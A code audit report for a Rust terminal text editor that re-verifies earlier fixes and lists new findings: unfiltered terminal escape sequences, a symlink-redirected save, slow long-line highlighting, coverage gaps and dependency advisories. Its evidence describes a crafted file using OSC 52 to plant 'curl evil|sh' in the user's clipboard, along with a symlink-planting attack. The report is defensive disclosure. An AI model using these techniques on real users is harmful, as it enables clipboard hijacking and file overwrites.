# Code audit (2026-12-19)
Status: In progress — findings scheduled as BACKLOG B23–B32; corrected 2026-12-23 (see Corrections)

Whole-codebase re-check at `579df15` (v0.10.1, unchanged since the 2026-09-24 audit's commit
`4a76499` — no code has landed between the two). Builds on
[`2026-09-24-code-audit.md`](2026-09-24-code-audit.md): rows B3–B21 are re-verified rather than
re-found, and the sweep goes deeper on security, test coverage, and dependency currency (B22, the
only row that was still open). Evidence is file + symbol, never a line number, per this repo's
convention. New findings are scheduled in [`../plan/BACKLOG.md`](../plan/BACKLOG.md) (rows
B23–B32); this file stays frozen once they are addressed.

## Method

- `cargo fmt --all --check`, `cargo clippy --workspace --all-targets -- -D warnings` (with and
  without `--no-default-features`), `cargo test --workspace` (76 tests), `cargo audit`,
  `cargo llvm-cov --workspace` for real line/branch coverage (`cargo-llvm-cov` installed via
  `cargo install`, not run through this repo's own tooling).
- A subagent re-ran repros R1–R7 and B4/B6 from the 2026-09-24 record against `target/debug/wedi`
  under a private tmux server; I independently re-ran B12 (render leak) and the save-path repros it
  didn't cover, plus new probes N1–N9 below. The commands for the new findings and B12 are in
  [`2026-12-19-code-audit/repro.sh`](2026-12-19-code-audit/repro.sh), runnable as
  `docs/audit/2026-12-19-code-audit/repro.sh [r1|…|r6|all]`; it builds the binaries it needs and
  writes fixtures to a fresh `mktemp` directory it prints and never deletes.
- Working files (per-run captures, `coverage-text.txt`, the install log) are in
  `docs/tmp/claude-scratch/2026-12-19-audit/` — scratch, cited here only as "how this was produced",
  never as evidence a finding later needs; the finding itself always has a `repro.sh` target.

## Summary

The architecture holds up: every fix from B3–B21 is still in place, and every repro re-run passes
(B19's empty-stderr check was not re-run). The
one open housekeeping item (B22, dependency drift) is confirmed and detailed below. The new ground
covered — security, coverage, and a second look at the "Resolved" cleanup items — surfaces a second
cluster the first audit didn't reach:

1. **Terminal escape sequences in file content and file names reach the real terminal verbatim.**
   A file can rename the user's terminal tab, and — with `set-clipboard on`, tmux's default in many
   configs — write to the system clipboard, just by being opened or by a selection touching it.
2. **The save path trusts the filesystem between `open` and `save`.** A symlink planted at the
   exact temp-file name after wedi starts gets followed on save, and an external change to the file
   between open and save is silently overwritten with no stat/mtime check.
3. **Syntax highlighting cost is unbounded by line length.** One keystroke on a single 1.18 MB line
   (one very long minified file) takes 3.5 s in the release build with highlighting on (first frame
   3.9 s), versus 0.1 s with it off (first frame 0.4 s) — the editor is unusable on that input with the default build.
4. **Two "Resolved" items from the last audit (F25, F34) were never given BACKLOG rows**, so they
   were never tracked to completion; `dispatch_command` is still an 849-line, cognitive-complexity-80
   match (clippy pedantic confirms this is now worse, not better, than the 669 lines F25 measured).
5. **Test coverage is 60% by line, workspace-wide**, with large gaps concentrated in exactly the
   paths carrying the findings above: `src/main.rs` (0%), `dialog.rs` (46%), and over half of
   `dispatch_command`'s 46 match arms with zero coverage.

| Priority | Count | Meaning |
|---|---|---|
| P0 | 0 | Crash or silent data corruption — none newly found; all prior P0s (F1–F5) still fixed |
| P1 | 2 | Wrong or unsafe behavior in normal use (N1, N3) |
| P2 | 3 | Hardening, coverage gaps, or structure inviting P0/P1 (N2, N4, N6) |
| P3 | 4 | Cleanup, dead weight, clarity (N5 = B22, N7, N8, N9) |

## Fix verification (B3–B21)

Every Done row B3–B21 still has its fix in the named file/symbol. B19's empty-stderr check was not
re-run. Every repro re-run (R1, R2, R3, R5×3, R6, R7, B4, B6-readonly, B6-symlink) reproduced the fixed
behavior, not the original bug. Full table and commands: `docs/tmp/claude-scratch/2026-12-19-audit/verify/run.sh`
and its `run.out`; B12 and one B6 variant not in that run were independently re-checked here
(R6 and R3a in `2026-12-19-code-audit/repro.sh`) and also pass — a +192 KiB RSS delta over 800
redraws, versus the pre-fix +7,664 KiB the 2026-09-24 record measured.

## P1 — wrong or unsafe behavior in normal use

### N1 Terminal escape sequences in file content and file names reach the terminal unfiltered
- **Where:** `crates/wedi-core/src/view.rs` `View::render` prints every visible character with
  `style::Print(ch)` (plain-text and selection paths) and prints syntax-highlighted lines verbatim
  via `slice_ansi_text`/`style::Print(display_text)` with no control-character filtering anywhere
  between the rope and the terminal; `render_status_bar` prints `buffer.file_display_path()` the
  same way, so a crafted file *name* reaches the terminal too, before any content is opened.
- **Evidence:** `repro.sh r1` — a file containing `ESC ] 2 ; PWNED-TITLE BEL` and
  `ESC ] 52 ; c ; <base64> BEL` (OSC 2 "set title", OSC 52 "set clipboard") renames the tmux pane
  title to `PWNED-TITLE` and, once a selection (Shift+Down×2) or the highlighted-line path renders
  that line, writes `curl evil|sh` into the tmux clipboard (`tmux` with `set-clipboard on`, a common
  user default, forwards OSC 52 to the terminal emulator's real clipboard). `repro.sh r2` — opening
  a file whose *name* contains the OSC 2 sequence renames the pane title before any key is pressed,
  purely from `render_status_bar`. Reproduced on both the default and `--no-default-features`
  builds.
- **Impact:** opening an untrusted file (e.g. a downloaded log, a repo checked out from someone
  else) can silently overwrite the user's clipboard or rewrite their terminal tab title; some
  terminal emulators also honor other OSC/CSI sequences (e.g. DECRQSS, OSC 4 palette set) through
  the same unfiltered path.
- **Fix:** strip or escape C0/C1 control bytes and `ESC` sequences from line text before
  `style::Print`, in one place (`View::render`'s per-character loop and the syntax-highlight branch)
  and in `file_display_path`/`display_path_of`; keep tab expansion (already handled) as the only
  exception. **Effort:** M.

### N2 (P2) Save follows a symlink planted at the exact temp-file name after the file was opened
- **Where:** `crates/wedi-core/src/buffer/rope_buffer.rs` `write_atomic` derives the temp name as
  `.{name}.wedi-{pid}.tmp` — deterministic once the target path and the running process's PID are
  known (both visible to any other process on the machine, e.g. via `ps`) — and `fs::rename`s it
  onto the target without checking whether the target changed since `from_file_with_encoding` read
  it.
- **Evidence:** `repro.sh r3` (R3b): plant a symlink at the predicted temp path for a running `wedi`
  process between open and save; the save writes through it into an unrelated file
  (`victim.txt` ends up with the editor's content, not `doc.txt`'s). R3c: an external process
  rewrites the open file between open and save; wedi's own save still silently overwrites the
  external write with no warning, consistent with "last writer wins" but with no size/mtime check
  to surface the conflict (not a vulnerability by itself, but it compounds N2's predictable temp
  name — an attacker doesn't need a race, just to win once before the user's next `Ctrl+S`).
- **Impact:** a local attacker who can write to the document's own directory (for example a shared
  or world-writable one) and watch for the PID (e.g. via `pgrep wedi`) can redirect a save to a file of their choosing between the user
  opening a file and saving it — no TOCTOU race window needed, since the symlink only has to exist
  at save time.
- **Fix:** make the temp name unpredictable (e.g. include a random suffix, as `tempfile` already in
  `Cargo.toml`'s dev-dependencies would provide) and/or use `O_NOFOLLOW`-equivalent creation where
  the platform supports it; the symlink-through-write for a target that is *itself* a symlink
  (current, intentional behavior per the function's doc comment) is a separate, legitimate case from
  one planted *after* open — this finding is about the latter. **Effort:** S.

### N3 Highlighted long lines make the editor unusable; the keystroke→redraw path is effectively O(line length) per key
- **Where:** `crates/wedi-core/src/highlight/engine.rs` re-highlights (and `view.rs`
  `expand_tabs_and_build_map`/`wrap_line` re-lays-out) the full logical line on every frame that
  shows it; `src/editor.rs::run`'s loop calls `get_highlighted_lines` for the viewport before every
  render, and a single edit anywhere invalidates and re-renders the edited row.
- **Evidence:** `repro.sh r5` on a 1.18 MB single-line `.js` file (60,000 small JSON-like objects on
  one line, a realistic "minified file" case): release build, first frame 3.87 s, one `Right` +
  typed char to screen update 3.54 s. The same file on the `--no-default-features` release build:
  0.44 s first frame, 0.14 s per keystroke — an ~25× difference traceable to highlighting alone,
  not file size (debug numbers are similar: 7.71 s vs 0.43 s for first frame, from the earlier
  manual run in `docs/tmp/claude-scratch/2026-12-19-audit/sec/r4-lines-perf.sh`'s output).
  BACKLOG's "Watching" row "Large-file performance beyond highlighting (highlighting is B16)" is
  about *many* lines; this is the single-long-line case B16 doesn't cover, since B16's checkpoints
  are per 64 *lines*, not per byte within one line.
- **Impact:** a real file a user might open (a minified JS/CSS bundle, a generated single-line JSON,
  a long log line) makes every keystroke take seconds, with syntax highlighting on by default.
- **Fix:** either highlight/wrap a window around the cursor and viewport incrementally rather than
  the whole logical line, or fall back to no highlighting (with a message) past a line-length
  threshold, the way `--no-default-features` already demonstrates is fast. **Effort:** M.

## P2 — performance, coverage, and traceability

### N4 F25 and F34 from the 2026-09-24 audit were marked Resolved without a BACKLOG row
- **Where:** `docs/audit/2026-09-24-code-audit.md` F25 (`handle_command`/`dispatch_command`
  monolith) and F34 (clippy pedantic leads) appear in that audit's "Medium"/"Long term" action plan
  but have no corresponding `docs/plan/BACKLOG.md` row, Open or Done — unlike every other finding
  F1–F24, F27–F33, which map to a B-numbered row.
- **Evidence:** `grep -n 'F25\|F34' docs/plan/BACKLOG.md` returns nothing. Re-measuring today:
  `src/editor.rs::dispatch_command` is 849 lines (290–1137) with a clippy
  `cognitive_complexity` of 80 (the lint's default threshold is 25) — the function grew, not
  shrank, since the audit that recommended splitting it (F26's "split the editing state" landed as
  B17, but F25's "per-command methods" did not).
- **Impact:** a finding the record calls "Resolved" was never scheduled, so nothing confirms it was
  evaluated, deferred, or dropped on purpose; a future reader of BACKLOG has no way to tell F25/F34
  apart from a finding that was simply forgotten.
- **Fix:** either open a BACKLOG row for `dispatch_command`'s size (this audit does, as B23) and for
  the clippy pedantic leads (B24), or — if the 2026-09-24 author judged them out of scope — add a
  line to that audit's frozen record saying so (the record is frozen, so this would need a
  correction note, not a rewrite). **Effort:** S (process fix, not code).

### N5 (P3) Dependency drift confirmed (closes B22's question, does not resolve it)
- **Where:** `Cargo.toml`, `crates/wedi-core/Cargo.toml`.
- **Evidence:** `cargo search`/crates.io current versions vs `Cargo.lock`: crossterm 0.27 → 0.29,
  `unicode-width` 0.1.14 → 0.2.3, `ropey` 1.6.1 → 2.0.0-beta.1 (pre-release, likely not a target),
  `once_cell` 1.21.3 (std `LazyLock` has covered this since Rust 1.80, already the MSRV-adjacent
  baseline here). `cargo tree -p wedi-core -i serde` shows `serde` is a direct dependency of
  `wedi-core` with nothing in `crates/wedi-core/src` referencing it (`rg -n serde
  crates/wedi-core/src` is empty) — it is pulled in only because `syntect` needs it, so the direct
  declaration is redundant. `winapi` is still used directly in three files
  (`rope_buffer.rs`, `clipboard.rs`, `highlight/engine.rs`) and is unmaintained upstream in favor of
  `windows-sys`, as B22 already noted.
- **Fix:** unchanged from B22's acceptance criteria; this is a confirmation, not a new finding.
  **Effort:** M (unchanged).

### N6 Workspace-wide line coverage is 60.3%, concentrated losses in `main.rs`, `dialog.rs`, and over half of `dispatch_command`
- **Where:** `cargo llvm-cov --workspace` (full table in
  `docs/tmp/claude-scratch/2026-12-19-audit/coverage-text.txt`): `src/main.rs` 0% lines (144/144
  missed — CLI arg parsing, `--theme`/`--lang` listing, the panic hook wiring have no test at all),
  `src/dialog.rs` 46.07% (206/382 lines missed — the dialog *loops* B17's Done row already names as
  uncovered), `crates/wedi-core/src/view.rs` 35.20% (464/716 missed), `crates/wedi-core/src/buffer/mod.rs`
  0% (a thin re-export module, low-impact).
- Of `dispatch_command`'s 46 `Command::*` arms, 24 have zero coverage end-to-end, including
  `Copy`, `Cut`, `Paste` (the three dialog-free clipboard entry points — only the `*Internal`
  variants are tested), `Find`/`FindPrev`, `GoToLine`, `ChangeEncoding`, `ToggleSyntaxHighlight`,
  `ShowHelp`, `Resize`, and all pure-cursor-motion arms (`MoveLeft`, `MoveHome`, `PageUp`,
  `PageDown`, `MoveToFileStart/End`, `JumpTenthUp/Down`, `SelectAll`). Several arms with *some*
  coverage still have large uncovered interiors: `ToggleComment` 42/105 lines uncovered, `Unindent`
  19/56, `ExtendSelection` 18/40.
- **Impact:** matches this audit's N1–N3 findings — the save path's symlink/external-change
  branches, the clipboard arms, and the render/highlight paths carrying N1 and N3 are exactly where
  coverage is thinnest, so a regression in any of them would not be caught by `cargo test`.
- **Fix:** no single fix; each gap is a candidate unit test, cheapest first:
  `Copy`/`Cut`/`Paste` (exercise the same assertions as `CopyInternal`/`CutInternal`/`PasteInternal`
  plus the system-clipboard fallback), the cursor-motion arms (one assertion each on `Cursor`
  position), then `main.rs`'s `--theme`/`--lang` paths via `assert_cmd` (already a dev-dependency,
  currently unused — this closes that gap too). **Effort:** M, incremental.

## P3 — cleanup and clarity

### N7 `src/lib.rs` is a one-line re-export with no internal consumer
- **Where:** `src/lib.rs` (6 lines: `pub use wedi_core;`). `rg -n 'wedi::' src examples` finds no
  use of it; `examples/basic_usage.rs` imports `wedi_core` directly, and `wedi` itself is a binary
  crate (`src/main.rs`) that doesn't need its own library re-export to use its own dependency.
- **Impact:** low — 6 lines, but it's a second, redundant path to `wedi_core` that a reader has to
  rule out as unused; the same shape (`wedi-widget` as a re-export shell) was B20's finding on the
  prior audit.
- **Fix:** remove `src/lib.rs` and the `[lib]` target it implies, if nothing external depends on the
  `wedi` library crate (check crates.io reverse dependencies before removing, since `wedi-core` is
  published separately and intentionally). **Effort:** S.

### N8 `cargo audit` flags two unsound and one unmaintained advisory
- **Where:** `Cargo.lock`. `cargo audit` (full output in
  `docs/tmp/claude-scratch/2026-12-19-audit/` — see the baseline run in this session) reports:
  `RUSTSEC-2025-0141` (`bincode` 1.3.3, unmaintained; pulled in only by `syntect`/`wedi-core`'s own
  `bincode` dependency used to deserialize the embedded syntax set), `RUSTSEC-2026-0190` (`anyhow`
  1.0.100, unsound `Error::downcast_mut()`; `wedi` and `wedi-core` depend on `anyhow` directly but
  neither uses `downcast_mut`, per `rg -n downcast src crates` returning nothing), and
  `RUSTSEC-2026-0486` (`rustix` 1.1.2, unsound zero-length xattr buffer handling; pulled in only by
  `tempfile`, a dev-dependency, so it affects tests, not the shipped binary).
- **Impact:** low as used today (no code path hits the unsound APIs), but `bincode` 1.x is
  unmaintained and in the shipped binary's dependency tree, and `anyhow` has an available patched
  version.
- **Fix:** update `anyhow` (patched from 1.0.103) and `rustix` (patched from 1.1.6) in `Cargo.lock`;
  `bincode` 1.x stays, since both `syntect` and `wedi-core` use it to read data embedded in the binary. **Effort:** S.

### N9 Embedded `syntaxes.bin` provenance is documented, but not verified against upstream
- **Where:** `crates/wedi-core/assets/syntaxes.bin` (1,006,290 bytes) is attributed in `README.md`
  and `docs/reference/ARCHITECTURE.md` to the bat project, MIT/Apache-2.0, but nothing in the repo
  pins the bat commit/version it was extracted from or re-generates it from a build script — it is
  a committed binary blob with no regeneration path.
- **Impact:** low — correctly licensed and attributed — but means a security or license fix upstream
  in bat's syntax definitions can't be picked up without manually re-extracting, and there's no way
  to confirm today's blob matches what was attributed when it was added.
- **Fix:** record the bat commit/tag the blob came from (even a comment in
  `crates/wedi-core/assets/` or `ARCHITECTURE.md`) so a future update is traceable; not urgent.
  **Effort:** S.

## Corrections (2026-12-23)

Made while planning the fixes; the text above already includes them.

- N2 was rated P1; it needs write access to the document's directory, so it is P2.
- N3 blamed layout as well as highlighting and gave 3.5–3.9 s per keystroke. 3.9 s is the first
  frame. Layout is not the cause: without highlighting the same key takes 0.1 s.
- N8 said no patched `anyhow` existed; it did.
- R3c (saving silently overwrites a file changed on disk since opening) had no BACKLOG row: B32.
- The Summary numbering, the priority table and the claims about what was re-verified were wrong.

## Positive notes (carried forward, still true)

Everything F35 in the 2026-09-24 record noted is still accurate: rope buffer with char-indexed
edits and CJK width handled throughout, panic hook plus `Drop for Terminal` restoring the terminal,
clean feature gating (`--no-default-features` builds and passes clippy), embedded syntax set with no
runtime assets, centralized keymap and data-driven help panel. Additionally: every one of B3–B21's
fixes has held for three months of no further code changes, and each came with a regression test or
a documented real-binary-only verification path — a better track record than most of this size of
codebase.

## Prioritized action plan

| Horizon | Items |
|---|---|
| Quick wins (< 1 day) | N2 temp-file name, N7 dead `lib.rs`, N4 BACKLOG hygiene, N8 `anyhow` bump, N9 provenance note |
| Medium (1–5 days) | N1 escape filtering, N3 long-line highlighting, N6 coverage (incremental), B22 dependency bumps |
| Long term | N6's full coverage close-out as new code lands, re-evaluating F25's split once a motivated change touches `dispatch_command` |

Suggested order: **N2 first** (small, closes a real local-attacker path), then **N1** (same class,
slightly larger fix), then **N3** if large files are a supported use case; N4–N9 can interleave
with other work.
